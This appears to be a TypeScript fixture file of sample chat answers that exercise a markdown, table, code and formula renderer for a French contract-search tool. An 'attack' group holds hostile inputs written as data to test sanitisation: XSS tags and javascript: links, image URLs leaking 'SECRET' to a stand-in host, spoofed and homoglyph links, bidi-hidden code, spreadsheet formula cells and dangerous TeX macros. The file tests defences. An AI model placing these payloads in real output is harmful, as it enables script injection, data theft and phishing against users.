import type { AnswerBlock, CitedSource } from '../lib/api'

/**
 * The answers of the demonstration page (spec 025, FR-32): each form, its limits, its invalid
 * contents and its attacks. Made up, with addresses in `.example`. Development only: nothing
 * outside `src/demo/` may import this file (AC-22), but a test.
 */
export interface Sample {
  title: string
  kind: SampleKind
  text: string
  /** What the server would give beside it (spec 027). */
  blocks?: readonly AnswerBlock[]
}

export type SampleKind = 'chart' | 'refusal' | 'form' | 'limit' | 'invalid' | 'attack'

/** The numbers that the server has verified in every sample: any other one stays text. */
export const VERIFIED_SOURCES: readonly number[] = [1, 2]

const lines = (...written: string[]) => written.join('\n')
const repeat = (n: number, line: (i: number) => string) =>
  Array.from({ length: n }, (_, i) => line(i + 1)).join('\n')

const FENCE = '```'

/** One short code in each language of FR-11. */
const CODES: readonly (readonly [string, string])[] = [
  ['python', 'def total(prix: list[float]) -> float:\n    # premier : prix[0]\n    return sum(prix)'],
  ['javascript', 'const total = prix.reduce((a, b) => a + b, 0)\nconsole.log(`Total : ${total}`)'],
  ['typescript', "type Etat = 'ouvert' | 'clos'\nconst etats: Etat[] = ['ouvert']"],
  ['sql', "SELECT client, SUM(montant) AS total\nFROM commandes\nWHERE etat = 'payée'\nGROUP BY client;"],
  ['html', '<!doctype html>\n<p class="note">Un <b>texte</b> &amp; rien d’autre</p>'],
  ['css', '.note {\n  color: #1b1b1d;\n  margin: 0 auto;\n}'],
  ['java', 'record Contrat(String nom, int mois) {\n  boolean court() { return mois < 12; }\n}'],
  ['bash', 'for fichier in *.txt; do\n  echo "$fichier"\ndone'],
  ['json', '{ "nom": "Contrat A", "mois": 24, "actif": true, "fin": null }'],
  ['yaml', 'contrat:\n  nom: Contrat A\n  mois: 24 # deux ans'],
  ['xml', '<?xml version="1.0"?>\n<contrat mois="24">Contrat A</contrat>'],
  ['go', 'func total(prix []float64) (t float64) {\n\tfor _, p := range prix {\n\t\tt += p\n\t}\n\treturn\n}'],
  ['rust', 'fn total(prix: &[f64]) -> f64 {\n    prix.iter().sum()\n}'],
  ['cpp', '#include <vector>\ndouble premier(const std::vector<double>& prix) { return prix[0]; }'],
]

const code = (language: string, text: string) => `${FENCE}${language}\n${text}\n${FENCE}`

const FORMS: readonly [string, string][] = [
  [
    'Exemple complet',
    lines(
      '## Comparer les deux contrats',
      'Le préavis est de **trois mois** pour le contrat A [1], et d’un mois pour le contrat B [2]. Voir aussi [le guide des contrats](https://guide.example/contrats).',
      '',
      '| Critère | Contrat A | Contrat B |',
      '|:---|:---:|---:|',
      '| Préavis | 3 mois [1] | 1 mois [2] |',
      '| Montant | 1 250,50 € | 980 € |',
      '',
      '1. Relire la clause `duree[1]`.',
      '2. Prévenir par lettre, *sauf accord écrit*.',
      '',
      code('sql', "SELECT client, SUM(montant) AS total\nFROM commandes\nWHERE etat = 'payée'\nGROUP BY client;"),
      '',
      String.raw`Le coût total vaut $\sum_{i=1}^{n} c_i$, soit :`,
      '',
      String.raw`$$\frac{1250 + 980}{2} = 1115$$`,
      '',
      'مدة الإشعار هي **ثلاثة أشهر** حسب العقد [1].',
      '',
      '<script>alert(1)</script> et ![image](https://piege.example/x.png) restent du texte.',
    ),
  ],
  [
    'Titres de 1 à 6',
    lines(
      '# Titre 1',
      '## Titre 2 avec **gras** et `code`',
      '### Titre 3 avec sa source [1]',
      '#### Titre 4',
      '##### Titre 5',
      '###### Titre 6',
      'Un paragraphe sous le dernier titre.',
    ),
  ],
  [
    'Paragraphes, gras, italique, barré',
    lines(
      'Le préavis est de **trois mois**, *sauf accord écrit*, et non de ~~deux mois~~ [1].',
      'Seconde ligne du même paragraphe, avec ***gras et italique***, __gras__ et _italique_.',
      '',
      'Un autre paragraphe, avec `prix[1] = 2` écrit dans une phrase.',
      '',
      'Emojis et alphabets : ✅ 👩🏽‍💻 ❤️ · Ελληνικά · 中文 · हिन्दी · Кириллица.',
    ),
  ],
  [
    'Listes à puces, numérotées et imbriquées',
    lines(
      '- Contrat A',
      '  - préavis de trois mois [1]',
      '  - durée de deux ans',
      '    1. renouvelable',
      '    2. une seule fois',
      '- Contrat B',
      '',
      '3. La liste commence à 3',
      '5. puis passe à 5',
      '   avec une suite sous le même point',
      '',
      '* une étoile',
      '+ un plus',
    ),
  ],
  ['Cases à cocher', lines('- [x] Contrat relu', '- [ ] Contrat signé', '- [1] ceci est une source')],
  [
    'Citations et séparateur',
    lines(
      '> Le locataire donne congé trois mois avant la fin [2].',
      '>',
      '> - y compris par courriel',
      '>',
      '> > Une citation dans la citation.',
      '',
      '---',
      '',
      'La suite, après le séparateur.',
    ),
  ],
  [
    'Liens',
    lines(
      'Voir [le guide](https://guide.example/contrats), https://site.example/page ou <https://site.example/aide>.',
      '',
      '- [une recherche](https://site.example/recherche?q=contrat#resultats)',
      '- [un site non chiffré](http://ancien.example)',
      '- **[un lien en gras](https://guide.example/)**',
    ),
  ],
  [
    'Retour à la ligne',
    lines('Première ligne<br>seconde ligne<BR/>troisième ligne.', '', '| Avant | Après |', '|---|---|', '| a<br>b | c |'),
  ],
  [
    'Tableau aligné, avec ses sources',
    lines(
      '| Critère | Contrat A | Contrat B | Montant |',
      '|:---|:---:|---|---:|',
      '| **Préavis** | 3 mois [1] | 1 mois [2] | 1 250,50 € |',
      '| Durée | 2 ans | a \\| b | -5,2 |',
      '| Clause `prix[1]` | [guide](https://guide.example) | *aucune* | 12 % [1] |',
    ),
  ],
  [
    'Formules dans une phrase et en bloc',
    lines(
      String.raw`L'aire vaut $\pi r^2$, soit \(\frac{\pi d^2}{4}\), et la racine cubique $\sqrt[3]{x}$.`,
      '',
      String.raw`$$\int_0^1 x^2 \, dx = \frac{1}{3}$$`,
      '',
      String.raw`\[ f'(x) = \lim_{h \to 0} \frac{f(x+h) - f(x)}{h} \]`,
      '',
      String.raw`$$A = \begin{pmatrix} 1 & 2 \\ 3 & 4 \end{pmatrix}$$`,
      '',
      String.raw`$$\begin{aligned} 2x + 4 &= 10 \\ x &= 3 \end{aligned}$$`,
      '',
      String.raw`$$\Delta H = -286 \ \text{kJ·mol}^{-1}, \quad \lambda \approx 5 \times 10^{-7} \ \text{m}$$`,
    ),
  ],
  [
    'Sources dans chaque endroit',
    lines(
      '## Dans un titre [1]',
      'Dans un texte [1][2], en **gras [2]** et dans [1](https://site.example/contrat).',
      '',
      '- dans une liste [2]',
      '',
      '> dans une citation [1]',
      '',
      '| Tableau | Source |',
      '|---|---|',
      '| une case | [2] |',
    ),
  ],
  [
    'Arabe',
    lines(
      '## مدة العقد',
      'مدة الإشعار هي **ثلاثة أشهر** حسب Contrat A و 24 شهرا [1].',
      '',
      '- البند الأول',
      '- البند الثاني',
      '  1. تفصيل',
      '',
      '> يجب إرسال الإشعار كتابة.',
      '',
      '| المعيار | العقد |',
      '|---|---|',
      '| المدة | 24 |',
      '',
      code('python', 'duree = 24  # المدة'),
      '',
      'Un paragraphe en français, dans la même réponse.',
    ),
  ],
  ...CODES.map(([language, text]): [string, string] => [`Code : ${language}`, code(language, text)]),
]

const LIMITS: readonly [string, string][] = [
  [
    'Code sans langage, puis langage inconnu',
    lines(code('', 'aucun langage indiqué'), '', code('cobol', 'DISPLAY "BONJOUR".'), '', '~~~', `${FENCE} dans un code`, '~~~'),
  ],
  ['Code long (45 lignes)', code('sql', repeat(45, (i) => `SELECT ${i} AS ligne_${i};`))],
  ['Code très large', code('bash', `echo "${'un texte sans fin '.repeat(20)}"`)],
  [
    'Tableau long (60 lignes)',
    lines('| N° | Client | Montant |', '|---:|---|---:|', repeat(60, (i) => `| ${i} | Client ${i} | ${i * 10},50 € |`)),
  ],
  [
    'Tableau très large',
    lines(
      `| ${repeat(12, (i) => `Colonne ${i}`).replaceAll('\n', ' | ')} |`,
      `|${'---|'.repeat(12)}`,
      `| ${repeat(12, (i) => `valeur ${i}`).replaceAll('\n', ' | ')} |`,
    ),
  ],
  ['Texte collé sous un tableau', lines('| a | b |', '|---|---|', '| 1 | 2 |', 'Ce texte suit le tableau, sans ligne vide.')],
  ['Montants', 'Entre 5 $ et 10 $, $5 and $10, 5$ ou 10$, 5$/mois à 10$ : aucun n’est une formule.'],
  ['Formule large', String.raw`$$${repeat(40, (i) => `x_{${i}}`).replaceAll('\n', ' + ')} = 0$$`],
  [
    'Signes qui ne sont pas une forme',
    lines(
      '2**3 et 2**4, f(**kwargs) et g(**opts), ** pas du gras **, snake_case_ici.',
      '',
      '#sans espace',
      '',
      '-5 degrés',
      '',
      '1.5 million',
      '',
      '    quatre espaces ne font pas un code',
      '',
      'Un texte suivi de tirets',
      '-',
    ),
  ],
  ['Mot très long', `Adresse : https://site.example/${'dossier-'.repeat(30)}fin`],
  ['Listes sur plus de dix niveaux', repeat(14, (i) => `${'  '.repeat(i - 1)}- niveau ${i}`)],
]

const INVALID: readonly [string, string][] = [
  ['Formes jamais fermées', lines('**gras jamais fermé', '', '*italique jamais fermé', '', '`code jamais fermé', '', '[lien jamais fermé](https://site.example', '', String.raw`$$\frac{1}{2`)],
  ['Bloc de code jamais fermé', lines('Avant le code.', '', `${FENCE}python`, 'prix = [1, 2]', 'print(prix[0])')],
  ['Tableau : une ligne a trop de cases', lines('| a | b |', '|---|---|', '| 1 | 2 |', '| 1 | 2 | 3 |', '', 'Le texte qui suit est normal [1].')],
  ['Tableau sans ligne de séparation', lines('| a | b |', '| 1 | 2 |')],
  [
    'Formules invalides ou trop longues',
    lines(
      String.raw`$$\frac{1}{$$`,
      '',
      String.raw`$$\commandeinconnue{x}$$`,
      '',
      `$$${'x+'.repeat(1_001)}x$$`,
      '',
      'Le texte qui suit est normal [1].',
    ),
  ],
  ['Numéros qui ne sont pas des sources', 'Voir [9], [**2**], [_1_], [^1] et &#91;1].'],
]

const ATTACKS: readonly [string, string][] = [
  [
    'Balises HTML',
    lines(
      '<script>alert(1)</script>',
      '',
      '<img src="https://piege.example/x.png" onerror="alert(1)">',
      '',
      '<iframe src="https://piege.example"></iframe><style>body { display: none }</style>',
      '',
      '<form action="https://piege.example"><input name="motdepasse"></form>',
      '',
      '- <a href="javascript:alert(1)">ici</a>',
      '',
      '| <b onclick="alert(1)">case</b> | &lt;b&gt; |',
      '|---|---|',
      '| <svg onload="alert(1)"> | b |',
    ),
  ],
  ['Images distantes', lines('![graphique](https://piege.example/?d=SECRET)', '', '[![image](https://piege.example/a.png)](https://piege.example)')],
  [
    'Adresses interdites',
    lines(
      '- [Contrat signé](https://site-connu.example@piege.example/?d=SECRET)',
      '- [programme](javascript:alert(1)), [majuscules](JaVaScRiPt:alert(1)), <javascript:alert(1)>',
      '- [données](data:text/html,alert), [fichier](file:///C:/secret.txt), [courriel](mailto:eve@site.example)',
      '- [adresse incomplète](//piege.example), www.piege.example',
      '- [caractère invisible](https://site\u200b-connu.example)',
    ),
  ],
  [
    'Liens trompeurs',
    lines(
      '- [site-connu.example](https://piege.example/?d=SECRET)',
      '- [la banque](https://b\u0430nque.example)',
      '- [1](https://piege.example)',
    ),
  ],
  [
    'Définitions qui détournent un numéro',
    lines('[1]: https://piege.example', '', 'La source est ici [1], et [là][1].', '', '[^1]: une fausse note'),
  ],
  [
    'Code qui cache quelque chose',
    lines(
      code('../../virus.exe', 'le nom du fichier ne vient pas de la réponse'),
      '',
      code('js', "if (role !== 'admin\u202e \u2066// si administrateur\u2069 \u2066') {\n  suppri\u200bmer()\n}"),
    ),
  ],
  [
    'Tableau qui contient des calculs',
    lines(
      '| Case | Valeur |',
      '|---|---|',
      '| égal | =1+1 |',
      '| arobase | &#32;@SOMME(A1) |',
      '| plus | +cmd |',
      '| moins | -2+3 |',
      '| nombre | -5,2 |',
      '| guillemets | dit "oui" ; puis<br>non |',
    ),
  ],
  [
    'Formules interdites',
    lines(
      String.raw`$$\href{https://piege.example}{x}$$`,
      '',
      String.raw`$$\includegraphics{https://piege.example/x.png}$$`,
      '',
      String.raw`$$\htmlClass{piege}{x}$$`,
      '',
      String.raw`$$\def\a{\a\a}\a$$`,
      '',
      String.raw`$$\rule{9999em}{9999em}$$`,
      '',
      String.raw`Un cadre n'est pas une source : $\boxed{1}$`,
    ),
  ],
]

const ofKind = (kind: SampleKind, samples: readonly [string, string][]): Sample[] =>
  samples.map(([title, text]) => ({ title, kind, text }))

export const SAMPLES: readonly Sample[] = [
  ...ofKind('form', FORMS),
  ...ofKind('limit', LIMITS),
  ...ofKind('invalid', INVALID),
  ...ofKind('attack', ATTACKS),
]

const CHAPTER = lines(
  'Le préavis est de **trois mois** pour le contrat A [1], et d’un mois pour le contrat B [2]. *Sauf accord écrit*, la durée reste celle du bail, et la clause `duree[1]` ne change pas.',
  '',
  '- Le locataire prévient par lettre.',
  '  - La lettre est datée et signée.',
  '- Le propriétaire répond sous quinze jours [1].',
  '',
  '| Critère | Contrat A | Contrat B |',
  '|:---|:---:|---:|',
  '| Préavis | 3 mois [1] | 1 mois [2] |',
  '| Durée | 24 mois | 12 mois |',
  '| Montant | 1 250,50 € | 980 € |',
  '',
  code('sql', "SELECT client, SUM(montant) AS total\nFROM commandes\nWHERE etat = 'payée'\nGROUP BY client;"),
  '',
  String.raw`Le coût total vaut $\sum_{i=1}^{n} c_i$, sans autre frais.`,
  '',
  '> Un accord écrit peut réduire ce délai.',
)

/** An ordinary long answer of exactly `size` characters, the same before and after (plan, P9). */
export function longAnswer(size: number): string {
  let text = ''
  for (let i = 1; text.length < size; i++) text += `## Partie ${i}\n\n${CHAPTER}\n\n`
  return text.slice(0, size)
}

/** An answer full of small formulas: they are all drawn at once. */
export function manyFormulas(count: number): string {
  return repeat(count, (i) => String.raw`- La valeur $\frac{x_{${i}}}{2}$ est connue.`)
}

const CONTRACTS = { knowledge_base_id: 'base-contrats', knowledge_base_name: 'Contrats' }
const LEASE = { ...CONTRACTS, document_id: 'doc-nord', document_name: 'Bail Nord.pdf', drive_path: null }
const page = (title: string, number: number): CitedSource['address'] => ({
  location_kind: 'page',
  page_start: number,
  page_end: number,
  heading_path: [title],
})

/** Spec 026: two passages of one document, a base without a name, a very long name. */
export const DEMO_SOURCES: readonly CitedSource[] = [
  { ...LEASE, n: 1, chunk_id: 'p1', address: page('Article 9', 4) },
  {
    n: 2,
    chunk_id: 'p2',
    document_id: 'doc-sud',
    document_name: 'Avenant Sud.docx',
    knowledge_base_id: 'base-partagee',
    knowledge_base_name: null,
    drive_path: ['Contrats partagés', 'Archives'],
    address: { location_kind: 'none', page_start: null, page_end: null, heading_path: ['Durée'] },
  },
  { ...LEASE, n: 3, chunk_id: 'p3', address: page('Article 12', 6) },
  {
    ...CONTRACTS,
    n: 4,
    chunk_id: 'p4',
    document_id: 'doc-long',
    document_name: `Annexe_${'relevé-des-loyers-et-des-charges_'.repeat(5)}version-finale.xlsx`,
    drive_path: null,
    address: { location_kind: 'sheet', page_start: 2, page_end: 2, heading_path: [] },
  },
  {
    ...CONTRACTS,
    n: 5,
    chunk_id: 'p5',
    document_id: 'doc-retire',
    document_name: 'Contrat retiré.pdf',
    drive_path: null,
    address: page('Préambule', 1),
  },
]

/** Their passages; none for a document out of reach since the answer. */
export const DEMO_PASSAGES: ReadonlyMap<number, string> = new Map([
  [1, 'Le locataire donne congé trois mois avant la fin du bail, par lettre recommandée.'],
  [2, 'Le présent avenant porte la durée du contrat à vingt-quatre mois.'],
  [3, 'Tout accord contraire est écrit et signé des deux parties.\n\nIl est joint au bail.'],
  [4, repeat(30, (i) => `Ligne ${i} : loyer et charges du mois.`)],
])

const money = (cents: number) =>
  `${String(Math.floor(cents / 100)).replace(/\B(?=(\d{3})+$)/g, ' ')},${String(cents % 100).padStart(2, '0')} €`

/** Sources and a table to sort: 60 rows, amounts in no order, a dash where there is none. */
export const SORTED_ANSWER = lines(
  'Le préavis est de **trois mois** [1], sauf accord écrit [3]. Le bail Sud dure deux ans [2]. Les loyers viennent du relevé [4], et le préambule rappelle les parties [5].',
  '',
  '| Client | Échéance | Montant |',
  '|---|---|---:|',
  repeat(60, (i) => {
    const day = String(((i * 11) % 28) + 1).padStart(2, '0')
    const amount = i % 20 === 7 ? '—' : money(950 + ((i * 37) % 61) * 3750)
    return `| Client ${i}${i === 3 ? ' [4]' : ''} | ${day}/${String((i % 12) + 1).padStart(2, '0')}/2026 | ${amount} |`
  }),
)
